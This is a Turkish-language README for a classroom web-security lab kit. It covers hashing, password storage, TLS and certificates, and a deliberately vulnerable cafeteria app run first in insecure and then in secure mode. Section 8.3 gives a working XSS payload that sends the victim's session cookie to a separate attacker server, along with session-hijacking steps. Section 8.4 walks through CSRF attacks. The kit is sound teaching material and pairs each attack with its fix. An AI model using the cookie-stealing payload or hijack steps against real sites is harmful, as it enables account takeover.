# Web Güvenliği Deney Seti

Web Teknolojileri dersi · Kriptografi, SSL/TLS, sertifikalar, session ve cookie güvenliği

Bu set, derste gördüğünüz her kavramı **çalıştırıp gözle görmeniz** için hazırlandı. Deney 1–7 kısa komut satırı deneyleridir. Deney 8 ise asıl uygulamadır: aynı yemekhane uygulamasını önce **güvensiz** modda çalıştırıp saldırırsınız, sonra **güvenli** modda aynı saldırıların düştüğünü görürsünüz.

> **Yalnızca ders ve yerel makine içindir.** Güvensiz modu internete açmayın. Saldırıları başkasının sistemine denemeyin.

## Kurulum (bir kez)

Gerekenler: **Node.js 18 veya üstü** (`node -v` ile kontrol edin) ve bir tarayıcı (Chrome, yedek olarak Firefox).

```bash
npm install
npm run kontrol      # her şey çalışıyor mu? Son satırda "Derse hazırsınız" yazmalı
```

Bütün komutlar Windows, macOS ve Linux'ta aynıdır. Ek bir araç (OpenSSL, Git Bash) gerekmez.

## Deney listesi

| No | Komut | Konu | Slayt | Süre |
|---|---|---|---|---|
| 1 | `npm run d1` | Hash ve çığ etkisi, bütünlük, MD5/SHA-1 neden kırık | 5, 8 | 2 dk |
| 2 | `npm run d2` | Parola saklama: düz metin → SHA-256 → scrypt, sözlük saldırısı, hız ölçümü | 9 | 3 dk |
| 3 | `npm run d3` | AES-256-GCM ile şifreleme, bütünlük etiketi, ECB'nin zayıflığı | 6 | 2 dk |
| 4 | `npm run d4` | X25519 anahtar anlaşması, Ed25519 imza, RSA, anahtar boyları | 7, 10 | 3 dk |
| 5 | `npm run d5` | HMAC ile imzalı session cookie'si, JWT'nin içi, `alg:none` | 10, 20, 23 | 3 dk |
| 6 | `npm run d6` | Gerçek bir sitenin TLS sürümü, şifre takımı, sertifika zinciri, HSTS (internet gerekir) | 12–16, 19 | 3 dk |
| 7 | `npm run d7` | Kendi kök → ara → yaprak zincirimiz, yerel HTTPS, dört doğrulama testi | 15–17 | 4 dk |
| 8 | `npm run guvensiz` / `npm run guvenli` | Yemekhane uygulaması: cookie, oturum sabitleme, XSS, CSRF | 20–27 | 20 dk |
| K | `npm run kontrol` | Deney 8'in otomatik testi: iki modu karşılaştıran tablo | — | 1 dk |

Her deney sonunda **tartışma soruları** yazdırılır. Deney 6 başka bir siteyle de çalışır: `npm run d6 -- www.google.com`

## Deney 8 · Yemekhane uygulaması: saldır, sonra kapat

İki terminal açın:

```bash
# Terminal 1 – saldırgan sitesi       → http://127.0.0.1:4000
npm run saldirgan

# Terminal 2 – yemekhane uygulaması   → http://localhost:3000
npm run guvensiz
```

Kullanıcılar: `ogrenci01 / Konya42!` ve `ogrenci02 / Selcuklu7?`. Sayfanın üstündeki rozet **turuncu** ise güvensiz, **yeşil** ise güvenli moddasınız.

`localhost` ile `127.0.0.1` tarayıcı için **farklı sitedir**. SameSite farkını görebilmek için uygulamayı hep `localhost:3000`, saldırganı hep `127.0.0.1:4000` ile açın.

### 8.1 Cookie'yi incele
1. `http://localhost:3000/login` açın. Sayfadaki **oturum ID'sinin** ilk 8 karakterini not edin. Giriş yapın.
2. F12 → Application → Cookies → `http://localhost:3000`. `sid` satırındaki **HttpOnly**, **Secure**, **SameSite** sütunlarına bakın.
3. Console'a `document.cookie` yazın.

**Güvensiz:** HttpOnly boş, `document.cookie` → `sid=s%3A…`. **Güvenli:** HttpOnly ✓, SameSite Lax, `document.cookie` boş.

### 8.2 Oturum sabitleme (session fixation)
Girişten sonra ana sayfadaki ID'yi not ettiğinizle karşılaştırın. Terminal 2 de `önceki ID → yeni ID` satırını basar.

**Güvensiz:** ID aynı kalır. **Güvenli:** `req.session.regenerate()` ile ID değişir.

### 8.3 XSS ile oturum çalma (session hijacking)
1. Ziyaretçi defterine şu satırı yapıştırıp gönderin:
   ```html
   <img src=x onerror="new Image().src='http://127.0.0.1:4000/topla?c='+encodeURIComponent(document.cookie)">
   ```
2. Terminal 1'de `[ÇALINAN COOKIE] sid=s%3A…` satırı belirir.
3. Gizli pencere açın (Ctrl+Shift+N) → `http://localhost:3000/login` açın, **giriş yapmayın** → F12 → Application → Cookies → `sid` değerine çift tıklayıp çalınan değeri (`sid=`'den sonrası) yapıştırın → `http://localhost:3000/` açın.

**Güvensiz:** Parola girmeden ogrenci01 olarak içeridesiniz. **Güvenli:** Satır düz metin olarak görünür; kaçışlama, CSP ve HttpOnly üç ayrı savunma hattıdır.

### 8.4 CSRF (siteler arası istek sahteciliği)
Chrome, cookie oluştuktan sonraki **ilk 2 dakika** içinde başka siteden gelen POST isteğine izin verir ("Lax+POST" istisnası). Bu yüzden **önce POST'u** deneyin:

1. Uygulamada **Çıkış** yapın ve **hemen** tekrar giriş yapın.
2. Yeni sekmede `http://127.0.0.1:4000` → **CSRF – otomatik gönderilen POST formu**. Bakiye 100 TL azalır.
3. Saldırgan sayfasına dönün → **CSRF – GET ile aktarım**. 50 TL daha gider.

**Güvensiz:** Toplam 150 TL saldırgana gider. **Güvenli:** POST'ta cookie gönderilmez (SameSite=Lax), giriş sayfasına atılırsınız; GET `405` döner. Firefox'ta 2 dakika kısıtı yoktur.

### 8.5 Güvenli moda geç ve tekrarla
Terminal 2'de **Ctrl+C**, sonra `npm run guvenli`. Sunucu yeniden başladığı için bakiyeler 500 TL'ye döner ve tekrar giriş yapmanız gerekir. 8.1–8.4'ü tekrarlayın.

| Saldırı | Güvensiz mod | Güvenli mod | Savunma (`uygulama/app.js`) |
|---|---|---|---|
| Cookie okuma | `sid=…` görünür | boş | `httpOnly: true` |
| Oturum sabitleme | ID aynı | ID değişir | `req.session.regenerate()` |
| XSS | script çalışır | düz metin | `kacis()`, CSP başlığı |
| CSRF POST | 100 TL gider | reddedilir | `sameSite: 'lax'`, `csrfKontrol` |
| CSRF GET | 50 TL gider | 405 | GET durum değiştirmez |

### 8.6 (İsteğe bağlı) HTTPS ile güvenli mod
```bash
npm run d7 -- --test        # sertifikalar/ klasörünü oluşturur
npm run guvenli-https       # https://localhost:3443
```
Tarayıcı "Bağlantınız gizli değil" uyarısı verir (kök CA'mız güven deposunda değil). Uyarıyı geçince cookie adının `__Host-sid` olduğunu, **Secure** işaretini aldığını ve `Strict-Transport-Security` başlığının geldiğini görün.

## Sorun giderme

| Belirti | Çözüm |
|---|---|
| `Cannot find module 'express'` | `npm install` yapılmamış. |
| `EADDRINUSE` (3000/3443/4000 dolu) | Eski sunucu açık. Diğer terminallerde Ctrl+C. |
| CSRF POST Chrome'da çalışmadı | 2 dakika doldu. Çıkış + giriş yapıp hemen tekrar deneyin ya da Firefox kullanın. |
| Gizli pencerede `sid` cookie'si yok | Önce `localhost:3000/login` açın, cookie o an oluşur. Yapıştırdıktan sonra sayfayı yenileyin. |
| Terminal 1'de çalınan cookie görünmüyor | Saldırgan sunucusu açık mı? Rozet turuncu mu? |
| Güvenli moda geçince giriş sayfasına atıyor | Normal: sunucu yeniden başladı, eski oturum geçersiz. |
| `npm run d6` bağlanamıyor | İnternet yok ya da kurum ağı engelliyor. Deney 7 internetsiz çalışır. |
| Renkler bozuk görünüyor | `RENK=0` ile çalıştırın ya da Windows Terminal kullanın. |

## Dosyalar

| Yol | İçerik |
|---|---|
| `deneyler/01-hash.js` … `07-sertifika-zinciri.js` | Komut satırı deneyleri; her biri yorumlu ve tek başına okunabilir |
| `uygulama/app.js` | Yemekhane uygulaması. İki mod arasındaki farklar `GUVENLI ? … : …` ile işaretli |
| `uygulama/saldirgan.js` | Saldırgan sitesi: CSRF sayfaları ve çalınan cookie toplayıcı |
| `kontrol/otomatik-test.js` | İki modu otomatik deneyip tablo basan kontrol betiği |
| `ortak/yazdir.js` | Renkli terminal çıktısı yardımcıları |
| `sertifikalar/` | Deney 7 çalışınca oluşur (ders amaçlı; güven deposuna eklemeyin) |

## Kendi projeniz için kontrol listesi

- [ ] Parolalar Argon2id, scrypt ya da bcrypt ile saklanıyor (Deney 2)
- [ ] Session secret `.env` dosyasında, Git'e girmiyor (Deney 5)
- [ ] Girişte session ID yenileniyor (8.2)
- [ ] Cookie: `HttpOnly`, `Secure`, `SameSite=Lax`, mümkünse `__Host-` öneki (8.1, 8.6)
- [ ] Kullanıcı girdisi sayfaya kaçışlanarak basılıyor, CSP başlığı var (8.3)
- [ ] Durum değiştiren işlemler POST + CSRF token ile (8.4)
- [ ] Sunucu yalnız TLS 1.2/1.3 açık, tam zincir gönderiyor, HSTS var (Deney 6, 7)
